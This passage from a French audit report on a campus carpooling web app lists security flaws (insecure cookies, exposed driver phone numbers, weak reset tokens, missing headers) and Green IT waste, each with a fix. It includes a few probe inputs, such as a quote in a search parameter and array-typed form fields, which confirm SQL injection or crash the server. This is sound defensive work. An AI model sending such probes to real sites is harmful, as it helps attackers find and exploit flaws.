- **Problème** : httpOnly: false rend connect.sid lisible par JavaScript : la XSS des commentaires suffit à voler la session. secure: false et un serveur en HTTP simple (app.listen sans TLS) font circuler le cookie en clair sur le Wi-Fi du campus. SameSite n'est pas défini et aucun jeton CSRF n'existe : un site tiers peut soumettre un formulaire vers /compte/:id/profil au nom d'un membre connecté dans les navigateurs qui n'appliquent pas Lax par défaut. saveUninitialized: true crée en plus une session (MemoryStore, non prévu pour la production) pour chaque visiteur.

```js
app.use(session({
  secret: process.env.SESSION_SECRET || "covo****",
  resave: true,
  saveUninitialized: true,
  cookie: { secure: false, httpOnly: false },
}));
```

**Correction** : app.set("trust proxy", 1); // derrière un proxy TLS
app.use(session({
  secret: process.env.SESSION_SECRET, name: "sid", resave: false, saveUninitialized: false,
  cookie: { secure: true, httpOnly: true, sameSite: "lax", maxAge: 2 * 60 * 60 * 1000 },
  store: /* connect-sqlite3 ou équivalent */
}));
et ajouter un jeton CSRF (csrf-sync ou csrf-csrf) sur les routes POST.

### SEC-11
**🟠 Majeure — Téléphones (et e-mails) des conducteurs exposés aux visiteurs anonymes sur la page d'accueil**

- **Où** : `views/index.ejs:28`
- **Autres occurrences** : `routes/trajets.js:17`
- **Référentiel** : OWASP A01:2021 – Contrôle d'accès défaillant
- **Problème** : GET / est public et la requête charge m.telephone et m.email de chaque conducteur ; la vue affiche le prénom et le numéro de téléphone. N'importe qui (y compris un robot) aspire en une requête la liste prénom + téléphone de tous les conducteurs du campus, sans compte ni réservation : démarchage, harcèlement, non-conformité RGPD (minimisation).

```ejs
          <p class="details"><%= t.dateLisible %> · <%= t.prix %> € · <%= t.prenom %> · <%= t.telephone %></p>
```

**Correction** : Retirer m.telephone et m.email de la requête de liste ; n'afficher le téléphone qu'à un membre connecté ayant une réservation sur le trajet (contrôle côté serveur dans GET /trajet/:id).

### SEC-12
**🟡 Mineure — Jeton de réinitialisation de mot de passe prévisible (Math.random), sans expiration et stocké en clair**

- **Où** : `routes/compte.js:21-23`
- **Référentiel** : OWASP A02:2021 – Défaillances cryptographiques
- **Problème** : Le jeton fait 8 caractères base36 issus de Math.random (générateur non cryptographique, prédictible), n'expire jamais et est stocké en clair, donc lisible via /covoit.db ou l'injection SQL. N'importe qui peut aussi régénérer le jeton de n'importe quel e-mail sans limite. Aucune route ne consomme encore ce jeton (et aucun e-mail n'est envoyé) : impact actuel limité, mais la faille devient critique (prise de compte) dès que la réinitialisation sera branchée.

```js
router.post("/mot-de-passe-oublie", function (req, res) {
  const jeton = Math.random().toString(36).slice(2, 10);
  db.run("UPDATE membres SET jeton_reinit = ? WHERE email = ?", [jeton, req.body.email]);
```

**Correction** : const jeton = crypto.randomBytes(32).toString("base64url");
const empreinte = crypto.createHash("sha256").update(jeton).digest("hex");
// stocker empreinte + expiration (15-30 min), usage unique, envoyer le jeton uniquement par e-mail, limiter le débit.

### SEC-13
**🟡 Mineure — Aucune limitation de débit ni validation de schéma sur la connexion, le mot de passe oublié et les commentaires**

- **Où** : `routes/compte.js:11-12`
- **Autres occurrences** : `routes/compte.js:21`, `routes/trajets.js:44`, `server.js:11`
- **Référentiel** : OWASP A04:2021 – Conception non sécurisée
- **Problème** : Un attaquant enchaîne sans frein des milliers d'essais de mots de passe sur /compte/connexion, réécrit en boucle les jetons de /compte/mot-de-passe-oublie et inonde /trajet/:id/commentaire (champs sans limite de taille, trajet_id non vérifié, auteur libre). Avec express.urlencoded({ extended: true }), les champs peuvent arriver sous forme d'objets ou de tableaux (mdp[]=a fait lever une exception dans hacher, d'où une erreur 500 avec la pile d'appels ; auteur[x]=y atteint le binding sqlite3).

```js
router.post("/connexion", function (req, res, next) {
  db.get("SELECT * FROM membres WHERE email = ? AND mot_de_passe = ?", [req.body.email, hacher(req.body.mdp)],
```

**Correction** : express-rate-limit sur /compte/connexion (ex. 5 essais / 15 min par IP et par e-mail) et /compte/mot-de-passe-oublie ; validation de schéma (zod ou express-validator) : chaînes, longueurs max (texte ≤ 1000, auteur ≤ 50), e-mail valide, id entier existant ; express.urlencoded({ extended: false, limit: "10kb" }).

### SEC-14
**🟡 Mineure — Erreurs du géocodage non gérées sur la route publique GET / : arrêt du processus Node et épuisement du quota de la clé de production**

- **Où** : `routes/trajets.js:25-26`
- **Autres occurrences** : `routes/trajets.js:9`, `routes/trajets.js:12`, `routes/trajets.js:19`
- **Référentiel** : OWASP A04:2021 – Conception non sécurisée
- **Problème** : Impact de disponibilité, distinct du surcoût des appels N+1 traité en Green IT. Les appels à l'API de géocodage partent du callback async de db.all, sans try/catch ni délai d'expiration : si l'API est lente, en erreur (quota dépassé, panne) ou répond sans « resultats » (data.resultats[0] lève une exception, l. 12), la promesse rejetée n'est gérée par personne et, sous Node ≥ 15, le processus s'arrête : le site entier devient indisponible. La route est publique et chaque affichage consomme la clé de production : un robot qui rafraîchit l'accueil épuise le quota, ce qui provoque justement ces erreurs.

```js
    for (const trajet of liste) {
      trajet.position = await coordonnees(trajet.depart);
```

**Correction** : Supprimer l'appel tant que la position n'est utilisée par aucune vue (voir constat Green IT), ou géocoder une seule fois à la création du trajet et stocker les coordonnées. Si un appel reste nécessaire : axios.get(url, { timeout: 3000 }) dans un try/catch avec repli (position = null), et passer les erreurs à next(err) :
db.all(sql, params, async function (err, lignes) {
  try { … } catch (e) { return next(e); }
});

### SEC-15
**🟡 Mineure — Traces d'erreur détaillées renvoyées au client (gestionnaire d'erreurs par défaut, NODE_ENV non défini)**

- **Où** : `routes/trajets.js:19-20`
- **Autres occurrences** : `routes/trajets.js:36`, `routes/compte.js:14`, `routes/compte.js:31`, `package.json:7`
- **Référentiel** : OWASP A05:2021 – Mauvaise configuration de sécurité
- **Problème** : Les erreurs passent à next(err) sans gestionnaire personnalisé, et npm start lance node server.js sans NODE_ENV=production : Express renvoie alors la pile d'appels. GET /?ville=' affiche le message SQLITE_ERROR, qui confirme l'injection SQL et guide son exploitation ; les erreurs JavaScript (ex. mdp[]=a sur /compte/connexion) renvoient la pile d'appels avec les chemins du serveur.

```js
  db.all(sql, async function (err, lignes) {
    if (err) return next(err);
```

**Correction** : Ajouter en fin de server.js :
app.use(function (err, req, res, next) {
  console.error(err);
  res.status(500).send("Une erreur est survenue.");
});
et lancer en production avec NODE_ENV=production.

### SEC-16
**🟡 Mineure — En-têtes de sécurité HTTP absents (pas de helmet ni de CSP, X-Powered-By exposé)**

- **Où** : `server.js:8-11`
- **Référentiel** : OWASP A05:2021 – Mauvaise configuration de sécurité
- **Problème** : Aucun Content-Security-Policy (la XSS des commentaires s'exécute sans obstacle), pas de X-Frame-Options/frame-ancestors (clickjacking sur les formulaires), pas de HSTS ni de X-Content-Type-Options ; l'en-tête X-Powered-By: Express annonce le framework et facilite le ciblage des CVE de la version 4.17.1.

```js
const app = express();

app.set("view engine", "ejs");
app.use(express.urlencoded({ extended: true }));
```

**Correction** : const helmet = require("helmet");
app.disable("x-powered-by");
app.use(helmet({ contentSecurityPolicy: { directives: {
  "script-src": ["'self'", "https://unpkg.com"], "style-src": ["'self'", "https://unpkg.com", "https://cdnjs.cloudflare.com"],
  "img-src": ["'self'", "https://tile.openstreetmap.org"], "frame-src": ["https://www.openstreetmap.org"] } } }));
(déplacer l'attribut onclick de views/trajet.ejs ligne 14 dans carte.js).

### SEC-17
**🟡 Mineure — Feuilles de style et script tiers chargés depuis des CDN sans attribut integrity (SRI)**

- **Où** : `views/partials/entete.ejs:7-10`
- **Référentiel** : OWASP A08:2021 – Défaillances d'intégrité des logiciels et des données
- **Problème** : leaflet.js (unpkg) et les CSS Leaflet / Font Awesome (unpkg, cdnjs) sont chargés sur toutes les pages sans vérification d'intégrité : si le CDN ou le paquet est compromis, le script injecté s'exécute dans l'origine du site avec accès au cookie de session non HttpOnly.

```ejs
  <link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.css">
  <link rel="stylesheet" href="/public/css/style.css">
  <script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
```

**Correction** : Ajouter integrity="sha384-…" et crossorigin="anonymous" avec les empreintes publiées (leafletjs.com/download.html, cdnjs) ou héberger ces fichiers dans public/.

## 3. Green IT

### GREEN-01
**🟠 Majeure — Avatars PNG de 0,86 à 1,28 Mo (700×700) affichés en 48×48 px : jusqu'à 3,24 Mo par page d'accueil**

- **Où** : `public/img/avatars/membre-2.png`
- **Autres occurrences** : `public/img/avatars/membre-1.png`, `public/img/avatars/membre-3.png`, `views/index.ejs:25`, `public/css/style.css:38`, `views/trajet.ejs:4`
- **Référentiel** : CNUMR « Ne pas redimensionner les images côté navigateur » et « Optimiser les images » / RGESN thématique 5 (Contenus)
- **Problème** : Dans la liste des trajets, chaque avatar est envoyé en 700×700 px (490 000 pixels) pour un affichage en 48×48 (2 304 pixels), soit environ 213 fois trop de pixels (53 fois sur écran haute densité). Une ligne de trajet coûte donc environ 1 Mo d'image ; avec les trois conducteurs présents, la page d'accueil charge 3,24 Mo d'avatars en plus des 3,4 Mo de campus.png, soit 6,65 Mo d'images pour une page dont le contenu utile tient en quelques Ko. Sur la page d'un trajet, l'avatar de 0,86 à 1,28 Mo est en plus affiché sans dimension. Sévérité ramenée de « critique » à « majeure » par la relecture : surcoût réel et fréquent, mais ni exploitable ni bloquant (échelle commune).

```html
membre-1.png : 1 104 901 o ; membre-2.png : 1 278 621 o ; membre-3.png : 860 522 o (total 3 244 044 o), toutes « PNG image data, 700 x 700, 8-bit/color RGB ». Liste d'accueil : <img src="/public/img/avatars/<%= t.avatar %>" class="avatar"> avec .avatar { width: 48px; height: 48px; } (style.css l. 38-42). Page trajet : class="avatar-grand", classe sans aucune règle CSS (grep : 0 occurrence dans style.css), donc affichée à sa taille native.
```

**Correction** : Générer à l'enregistrement de l'avatar deux vignettes WebP/AVIF : 96×96 px (liste, densité 2x) et 240×240 px (page trajet), servies avec srcset et des attributs width/height ; définir une règle CSS pour .avatar-grand. Une vignette de 96×96 en WebP pèse typiquement quelques Ko : gain estimé de plus de 99 % sur la liste (environ 3,2 Mo économisés par affichage de la page d'accueil avec trois conducteurs).

### GREEN-02
**🟠 Majeure — Image d'accroche campus.png de 3,4 Mo en PNG (photo 1700×900) chargée sur la page d'accueil**

- **Où** : `public/img/campus.png`
- **Autres occurrences** : `views/index.ejs:4`, `public/css/style.css:26`
- **Référentiel** : CNUMR « Optimiser les images » et « Adapter les images au contexte d'affichage » / RGESN thématique 5 (Contenus)
- **Problème** : Une photographie stockée en PNG (format sans perte, sans couche alpha utile ici) pèse 3,4 Mo à elle seule. Elle est la première image de la page d'accueil, donc téléchargée à chaque premier chargement de la page la plus visitée, y compris sur mobile où l'écran fait 360 à 430 px de large : la même image de 1700 px est envoyée à tous les terminaux. C'est l'essentiel du poids de la page (style.css, carte.js et logo.svg totalisent 2 158 octets). Sévérité ramenée de « critique » à « majeure » par la relecture : surcoût réel et fréquent, mais ni exploitable ni bloquant (échelle commune).

```html
campus.png : 3 408 485 octets (wc -c), « PNG image data, 1700 x 900, 8-bit/color RGB » (file) ; appelée sans srcset ni sizes : <img src="/public/img/campus.png" alt="Parking du campus de Beaulieu au petit matin"> (index.ejs l. 4), affichée en width: 100% (style.css l. 26-29).
```

**Correction** : Convertir en WebP ou AVIF avec perte (qualité 70-80) et générer plusieurs largeurs (par ex. 480, 960, 1600 px) servies via <img srcset="… 480w, … 960w, … 1600w" sizes="100vw" width="1700" height="900">. Ordre de grandeur attendu : 150 à 250 Ko en 1600 px et moins de 60 Ko en 480 px, soit plus de 90 % d'octets en moins par visite (estimation, à vérifier après conversion).

### GREEN-03
**🟠 Majeure — Polling toutes les 2 s de /api/places : 1 800 requêtes par heure et par onglet ouvert sur une page trajet**

- **Où** : `public/js/carte.js:6-15`
- **Autres occurrences** : `routes/trajets.js:51`, `public/js/carte.js:18`
- **Référentiel** : CNUMR « Limiter le nombre de requêtes HTTP » et « Éviter les rafraîchissements automatiques » / RGESN thématique 6 (Frontend)
- **Problème** : Dès qu'une page trajet est ouverte, le navigateur interroge le serveur toutes les 2 secondes, sans fin, même onglet en arrière-plan et sans tenir compte de la visibilité : 30 requêtes/minute, 1 800/heure par onglet. Chaque appel traverse le middleware de session (resave: true, donc réécriture de session) et exécute une requête SQLite, alors que le nombre de places ne change qu'au moment d'une réservation. En plus, reserver() recharge toute la page (location.reload(), l. 18), ce qui rejoue tous les chargements.

```js
setInterval(function () {
    fetch("/api/places/" + zonePlaces.dataset.trajet) … 
  }, 2000);
```

**Correction** : Supprimer le polling : afficher les places au rendu serveur et les mettre à jour seulement après une réservation (réponse du POST). Si le temps réel est vraiment requis, utiliser Server-Sent Events, ou un intervalle d'au moins 30-60 s suspendu quand document.visibilityState vaut « hidden ». Remplacer location.reload() par la mise à jour des pastilles. Gain : de 1 800 requêtes/h/onglet à 0 (ou 60 au plus avec un intervalle de 60 s).

### GREEN-04
**🟠 Majeure — Géocodage externe appelé une fois par trajet (N+1 séquentiel) à chaque affichage de l'accueil, résultat jamais utilisé**

- **Où** : `routes/trajets.js:8-13, 25-28`
- **Autres occurrences** : `routes/trajets.js:9`, `routes/trajets.js:26`
- **Référentiel** : CNUMR « Mettre en cache les données calculées souvent utilisées » et « Éviter les requêtes dans une boucle » / RGESN thématique 7 (Backend)
- **Problème** : Pour chaque requête GET / , le serveur effectue un appel HTTP vers une API de géocodage tierce par trajet listé, l'un après l'autre (await dans la boucle). La liste n'est pas bornée (voir constat pagination) : 50 trajets = 50 requêtes externes et 50 allers-retours réseau à chaque visite et à chaque recherche. Les mêmes villes de départ sont géocodées encore et encore, et la valeur trajet.position n'est utilisée par aucune vue : 100 % de ces appels sont perdus (réseau, CPU chez le fournisseur, quota de clé, temps de réponse). Ces appels non protégés peuvent en outre arrêter le serveur en cas d'erreur de l'API (risque de disponibilité traité dans le constat sécurité dédié) : la même correction règle les deux.

```js
for (const trajet of liste) {
      trajet.position = await coordonnees(trajet.depart);
      … }
avec coordonnees() = await axios.get(process.env.GEOCODAGE_URL, { params: { q: adresse, … } }). grep « position » dans views/ : 0 occurrence.
```

**Correction** : Supprimer l'appel tant que la position n'est pas affichée. Si elle devient nécessaire, la calculer une seule fois à la création du trajet et la stocker en base (colonnes lat/lng), ou au minimum mettre en cache par ville de départ. Gain : N requêtes HTTP externes en moins par affichage de l'accueil (N = nombre de trajets), et une page servie sans attente réseau.

### GREEN-05
**🟠 Majeure — Liste des trajets sans LIMIT ni pagination, trajets passés inclus, rendue en entier à chaque visite**

- **Où** : `routes/trajets.js:17-18`
- **Autres occurrences** : `views/index.ejs:23`
- **Référentiel** : CNUMR « Paginer les listes / limiter le nombre de résultats » / RGESN thématique 7 (Backend)
- **Problème** : La page d'accueil renvoie tous les trajets de la base, sans LIMIT et sans filtre sur la date : la liste grossit indéfiniment avec les trajets passés. Chaque ligne ajoute un appel de géocodage externe (constat N+1) et un avatar d'environ 1 Mo (constat avatars) : le coût de chaque visite croît sans borne avec l'historique.

```sql
const sql = "SELECT t.*, m.prenom, m.telephone, m.email, m.avatar FROM trajets t JOIN membres m ON m.id = t.conducteur_id " + "WHERE t.depart LIKE '%" + ville + "%' ORDER BY t.date"; puis trajets.forEach(…) dans index.ejs.
```

**Correction** : Filtrer les trajets à venir (WHERE t.date >= date('now')), ajouter LIMIT 20 OFFSET ? et une pagination (ou « voir plus »). Gain : volume de la page, du rendu et des requêtes associées plafonné à 20 trajets quelle que soit la taille de la base.

### GREEN-06
**🟠 Majeure — Ni compression HTTP ni cache navigateur : express.static sans maxAge, aucun middleware compression**

- **Où** : `server.js:12`
- **Autres occurrences** : `package.json:9`
- **Référentiel** : CNUMR « Compresser les ressources » et « Mettre en cache les ressources statiques (Cache-Control/Expires) » / RGESN thématique 8 (Hébergement)
- **Problème** : Par défaut, express.static envoie Cache-Control: public, max-age=0 : à chaque navigation, le navigateur redemande style.css, carte.js, logo.svg, campus.png et les avatars (au mieux réponses 304, soit une requête réseau par ressource et par page). Les réponses texte (HTML de la liste des trajets non bornée, CSS, JS, JSON du polling) partent sans gzip ni brotli. Aucun reverse proxy n'est fourni dans le dépôt pour compenser.

```js
app.use(express.static(__dirname)); (aucune option maxAge/immutable) ; aucune dépendance « compression » dans package.json (l. 9-17) ; grep -i « compression|Cache-Control|maxAge » sur les sources : 0 occurrence.
```

**Correction** : Ajouter le middleware compression (app.use(compression()) avant les routes) ou déléguer gzip/brotli au reverse proxy, et servir les ressources statiques avec un cache long et des noms versionnés : express.static(path.join(__dirname, "public"), { maxAge: "30d", immutable: true }). Gain : environ 6 requêtes conditionnelles en moins par navigation sur l'accueil et 60 à 80 % d'octets en moins sur le HTML/CSS/JS (ordre de grandeur habituel du gzip sur du texte).

### GREEN-07
**🟠 Majeure — Leaflet (CSS + JS bloquant) chargé sur toutes les pages pour une carte masquée par display: none**

- **Où** : `views/partials/entete.ejs:7, 10, 20`
- **Autres occurrences** : `public/css/style.css:22`, `public/js/carte.js:2`, `public/js/carte.js:3`, `views/partials/pied.ejs:4`
- **Référentiel** : CNUMR « Supprimer les fonctionnalités non essentielles » et « Limiter le nombre de requêtes HTTP » / RGESN thématique 6 (Frontend)
- **Problème** : Chaque page (accueil, trajet, erreur de connexion) télécharge et exécute la bibliothèque Leaflet complète (2 requêtes vers unpkg.com, avec résolution DNS et connexion TLS dédiées), puis instancie une carte et une couche de tuiles dans un conteneur que le CSS rend invisible. Rien n'est jamais montré à l'utilisateur : c'est du code mort chargé à chaque page. Le <script> est placé dans le <head> sans defer, il bloque l'affichage. La page trajet affiche par ailleurs sa propre carte via une iframe OpenStreetMap : la cartographie est donc chargée deux fois sur cette page.

```html
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css"> et <script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script> dans le <head> commun ; <div id="carte-fond" class="carte-fond"></div> avec .carte-fond { display: none; height: 400px; } ; carte.js : L.map("carte-fond").setView(…) puis L.tileLayer("https://tile.openstreetmap.org/{z}/{x}/{y}.png").addTo(carte). Poids des fichiers unpkg non mesuré : le CDN est inaccessible depuis l'environnement d'audit.
```

**Correction** : Retirer leaflet.css, leaflet.js, le div #carte-fond et les lignes 2-3 de carte.js tant que la carte de fond n'est pas affichée. Si une carte est utile, la charger uniquement sur la page qui l'affiche, avec defer, en auto-hébergeant Leaflet, et ne garder qu'une carte (Leaflet ou iframe, pas les deux). Gain : 2 requêtes tierces et le poids complet de Leaflet en moins sur toutes les pages.

### GREEN-08
**🟡 Mineure — Aucun index secondaire : commentaires.trajet_id et recherche LIKE '%…%' en parcours complet de table, commentaires sans LIMIT**

- **Où** : `db.js:8-11`
- **Autres occurrences** : `routes/trajets.js:38`, `routes/trajets.js:18`
- **Référentiel** : CNUMR « Créer des index sur les colonnes filtrées » / RGESN thématique 7 (Backend)
- **Problème** : Chaque affichage d'une page trajet parcourt toute la table commentaires pour trouver ceux du trajet, et renvoie tous les commentaires sans limite. La recherche par ville avec un joker en tête (LIKE '%x%') ne peut utiliser aucun index et lit toute la table trajets à chaque visite de l'accueil. Le coût CPU/disque croît avec le volume de données.

```sql
db.js : CREATE TABLE IF NOT EXISTS commentaires (id INTEGER PRIMARY KEY, trajet_id INTEGER, auteur TEXT, texte TEXT) ; aucun CREATE INDEX dans le dépôt (grep : 0). Filtres : WHERE trajet_id = ? (trajets.js l. 38, sans LIMIT) et WHERE t.depart LIKE '%" + ville + "%' (l. 18).
```

**Correction** : Ajouter CREATE INDEX IF NOT EXISTS idx_commentaires_trajet ON commentaires(trajet_id) (et idx_trajets_date ON trajets(date) pour le tri/filtre par date), paginer les commentaires (LIMIT 20), et rechercher par préfixe (LIKE ? avec ville + '%', paramétré) ou via une liste de villes normalisée indexée.

### GREEN-09
**🟡 Mineure — moment (4,2 Mo installé) et axios (0,45 Mo) embarqués côté serveur pour un seul appel chacun**

- **Où** : `package.json:10, 15`
- **Autres occurrences** : `routes/trajets.js:9`, `routes/trajets.js:27`
- **Référentiel** : CNUMR « Préférer les bibliothèques légères / limiter les dépendances » / RGESN thématique 3 (Architecture)
- **Problème** : Les deux bibliothèques ne sont utilisées que côté serveur (routes/trajets.js) : elles ne sont pas envoyées au navigateur, d'où une sévérité ramenée à mineure (le surcoût par visite suggéré par le scanner ne s'applique pas). Elles alourdissent néanmoins chaque installation, image de déploiement et la mémoire du processus pour un formatage de date et une requête GET. moment est en outre en mode maintenance.

```json
"axios": "0.27.2", "moment": "2.29.3" ; grep : un seul usage de chacun (axios.get l. 9, moment(trajet.date).format("dddd D MMMM [à] HH[h]mm") l. 27). Registre npm (dist.unpackedSize) : moment 2.29.3 = 4 229 297 o / 533 fichiers ; axios 0.27.2 = 445 714 o / 52 fichiers.
```

**Correction** : Formater la date avec new Intl.DateTimeFormat("fr-FR", { weekday: "long", day: "numeric", month: "long", hour: "2-digit", minute: "2-digit" }) et remplacer axios.get par fetch natif (Node ≥ 18, à fixer dans "engines"), ou supprimer l'appel de géocodage (voir constat N+1). Gain : environ 4,7 Mo de dépendances installées en moins.

### GREEN-10
**🟡 Mineure — SELECT * et colonnes chargées sans usage (membres, commentaires, email du conducteur)**

- **Où** : `routes/compte.js:12`
- **Autres occurrences** : `routes/trajets.js:38`, `routes/trajets.js:17`, `routes/compte.js:16`
- **Référentiel** : CNUMR « Ne se connecter à la base de données que si nécessaire / ne récupérer que les données utiles » / RGESN thématique 7 (Backend)
- **Problème** : Les requêtes ramènent des colonnes inutiles : la ligne membre entière (mot_de_passe, jeton_reinit, telephone, avatar…) est copiée dans la session, qui est réécrite à chaque requête (resave: true) ; id et trajet_id de chaque commentaire et l'email de chaque conducteur de la liste sont lus puis ignorés. Le surcoût unitaire est faible mais se répète à chaque requête.

```sql
compte.js l. 12 : db.get("SELECT * FROM membres WHERE email = ? AND mot_de_passe = ?", …) puis l. 16 : req.session.membre = membre; ; trajets.js l. 38 : db.all("SELECT * FROM commentaires WHERE trajet_id = ?", …) alors que trajet.ejs n'utilise que c.auteur et c.texte ; trajets.js l. 17 : m.email sélectionné, absent de index.ejs.
```

**Correction** : Lister les colonnes utiles : SELECT id, prenom, avatar FROM membres … (et ne mettre que id et prenom en session) ; SELECT auteur, texte FROM commentaires … ; retirer m.email de la requête d'accueil.

### GREEN-11
**🟡 Mineure — Sessions réécrites à chaque requête et créées pour chaque visiteur anonyme (resave et saveUninitialized à true)**

- **Où** : `server.js:13-18`
- **Autres occurrences** : `public/js/carte.js:7`
- **Référentiel** : CNUMR « Limiter les données stockées en session / stocker côté serveur le strict nécessaire » / RGESN thématique 7 (Backend)
- **Problème** : resave: true réenregistre la session à chaque requête dynamique même sans modification, dont les 1 800 appels/heure du polling par onglet ; saveUninitialized: true crée et conserve une session (et pose un cookie) pour chaque visiteur ou robot qui n'en a pas besoin. Le MemoryStore par défaut garde tout en mémoire du processus, avec en plus la ligne membre complète (constat SELECT *).

```js
app.use(session({ secret: …, resave: true, saveUninitialized: true, cookie: { … } })); sans option store (MemoryStore par défaut).
```

**Correction** : Passer resave: false et saveUninitialized: false, utiliser un store persistant avec expiration (par ex. connect-sqlite3 avec TTL) et ne stocker en session que l'identifiant du membre. Gain : plus d'écriture de session sur les requêtes qui ne la modifient pas, plus de session créée pour les visiteurs non connectés.

### GREEN-12
**🟡 Mineure — Font Awesome complet chargé depuis cdnjs pour 2 icônes (fa-car, fa-user), sur toutes les pages**

- **Où** : `views/partials/entete.ejs:8, 16-17`
- **Autres occurrences** : `views/partials/entete.ejs:7`, `views/partials/entete.ejs:10`
- **Référentiel** : CNUMR « Limiter le recours aux polices de caractères / préférer les icônes SVG » et « Limiter les services tiers » / RGESN thématique 6 (Frontend)
- **Problème** : La feuille all.css déclare l'ensemble des styles d'icônes de la bibliothèque et entraîne le téléchargement de sa police d'icônes, depuis un domaine tiers (requête DNS et connexion TLS supplémentaires, poids non maîtrisé), pour n'afficher que deux pictogrammes dans l'en-tête de chaque page. Avec Leaflet, le <head> commun fait appel à deux domaines tiers (cdnjs.cloudflare.com, unpkg.com).

```html
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.css"> ; grep « fa- » dans views/ et public/ : 2 icônes utilisées (<i class="fa-solid fa-car"></i>, <i class="fa-solid fa-user"></i>). Poids des fichiers cdnjs non mesuré : le CDN est inaccessible depuis l'environnement d'audit.
```

**Correction** : Remplacer les deux <i> par deux SVG inline (quelques centaines d'octets chacun, avec un libellé accessible) et supprimer le lien vers all.css. Gain : la feuille all.css, sa police d'icônes et un domaine tiers en moins sur chaque page.

### GREEN-13
**🟡 Mineure — Pas de chargement différé : avatars de la liste et iframe OpenStreetMap chargés immédiatement hors écran**

- **Où** : `views/trajet.ejs:16`
- **Autres occurrences** : `views/index.ejs:25`
- **Référentiel** : CNUMR « Charger les ressources à la demande (lazy loading) » / RGESN thématique 6 (Frontend)
- **Problème** : L'iframe OpenStreetMap, située sous l'avatar, les places et le bouton, charge une page cartographique complète (scripts et tuiles d'un domaine tiers) même si l'utilisateur ne fait pas défiler jusqu'à elle. Les avatars de la liste, placés sous l'image d'accroche pleine largeur, sont tous téléchargés au chargement, même ceux que l'utilisateur ne verra jamais.

```html
<iframe src="https://www.openstreetmap.org/export/embed.html?bbox=-1.66,48.10,-1.62,48.13" width="100%" height="300"></iframe> (trajet.ejs l. 16) ; <img src="/public/img/avatars/<%= t.avatar %>" class="avatar"> (index.ejs l. 25) ; grep « loading= » sur les vues : 0 occurrence.
```

**Correction** : Ajouter loading="lazy" sur l'iframe et sur les avatars de la liste (avec width et height), ou remplacer l'iframe par une image statique de la zone (ou un lien « Voir sur la carte »). Gain : la page cartographique tierce et les avatars hors écran ne sont plus chargés si l'utilisateur ne défile pas.

## Candidats écartés après vérification

Signalés par les scanners automatiques puis écartés par les agents après lecture du code (transparence sur les faux positifs).

| Règle | Où | Raison |
|---|---|---|
| css-non-minifie | `public/css/style.css` | Vérifié par l'agent (hors candidats du scanner) : 1 134 octets. Une minification ne ferait gagner que quelques centaines d'octets ; gain négligeable face aux images (6,65 Mo). Le vrai levier est la compression et le cache (constat dédié). |
| js-non-minifie | `public/js/carte.js` | Vérifié par l'agent (hors candidats du scanner) : 748 octets ; minification sans gain significatif. Le problème réel de ce fichier (polling toutes les 2 s, carte masquée) fait l'objet de constats. |
| build-ou-dependances-commites | `.gitignore:1` | Vérifié par l'agent : aucun dossier dist/, build/ ni node_modules/ dans le dépôt (node_modules/ est ignoré, inventaire : node_modules_commite = false, dossier_genere_commite vide), aucune source map publiée, pas de Dockerfile ni de CI à auditer. |
| cookie-non-securise | `server.js:17` | Doublon du candidat C016 (même ligne, même problème) : fusionné dans le constat sur le cookie de session. |
| redirection-ouverte | `routes/trajets.js:47` | Pas de redirection ouverte : la cible est toujours le chemin relatif "/trajet/" + req.params.id ; un paramètre de route ne contient pas de « / » brut et même décodé (%2F) l'URL reste sous /trajet/ sur la même origine ; res.redirect encode CR/LF. |
| xss-template | `views/index.ejs:1` | <%- include("partials/entete") %> est l'usage normal d'EJS pour inclure un partiel (HTML de confiance, nom de fichier constant) ; aucune donnée utilisateur. |
| xss-template | `views/index.ejs:44` | <%- include("partials/pied") %> : inclusion de partiel à nom constant, aucune donnée utilisateur. |
| xss-template | `views/trajet.ejs:1` | <%- include("partials/entete") %> : inclusion de partiel à nom constant, aucune donnée utilisateur. |
| xss-template | `views/trajet.ejs:34` | <%- include("partials/pied") %> : inclusion de partiel à nom constant, aucune donnée utilisateur. |
| dependance-vulnerable (CVE-2022-24785, moment) | `package.json:15` | Écart partiel du candidat C014 : la traversée de chemin CVE-2022-24785 est corrigée depuis moment 2.29.2, donc 2.29.3 n'est pas concernée. Le candidat reste confirmé pour CVE-2022-31129 (ReDoS, < 2.29.4) dans le constat sur les dépendances. |
| ssrf (vérification agent A10) | `routes/trajets.js:9` | Pas de SSRF : l'URL appelée vient de process.env.GEOCODAGE_URL, seule l'adresse (trajet.depart, lue en base) est passée en paramètre de requête q. Le risque réel de cet appel (quota, arrêt du processus) est traité en A04. |

## Méthode

1. **Explorer** — `tools/inventory.py` cartographie le dépôt (rôle et poids de chaque fichier, code généré, secrets en clair, lockfiles).
2. **Détecter (rappel)** — trois scanners déterministes (`scan_a11y.py`, `scan_security.py`, `scan_greenit.py`) produisent des *candidats* à partir de règles vérifiables issues du RGAA/WCAG, de l'OWASP Top 10 et du RGESN / 115 bonnes pratiques.
3. **Vérifier et compléter (précision)** — un agent spécialisé par axe relit chaque fichier concerné, confirme ou écarte chaque candidat, ajoute ce que les règles ne voient pas (logique métier, contexte) et propose une correction.
4. **Relire** — un agent relecteur dédoublonne, harmonise les sévérités et rédige la synthèse.
5. **Rapporter** — `tools/build_report.py` assemble ce document à partir des constats structurés (JSON).
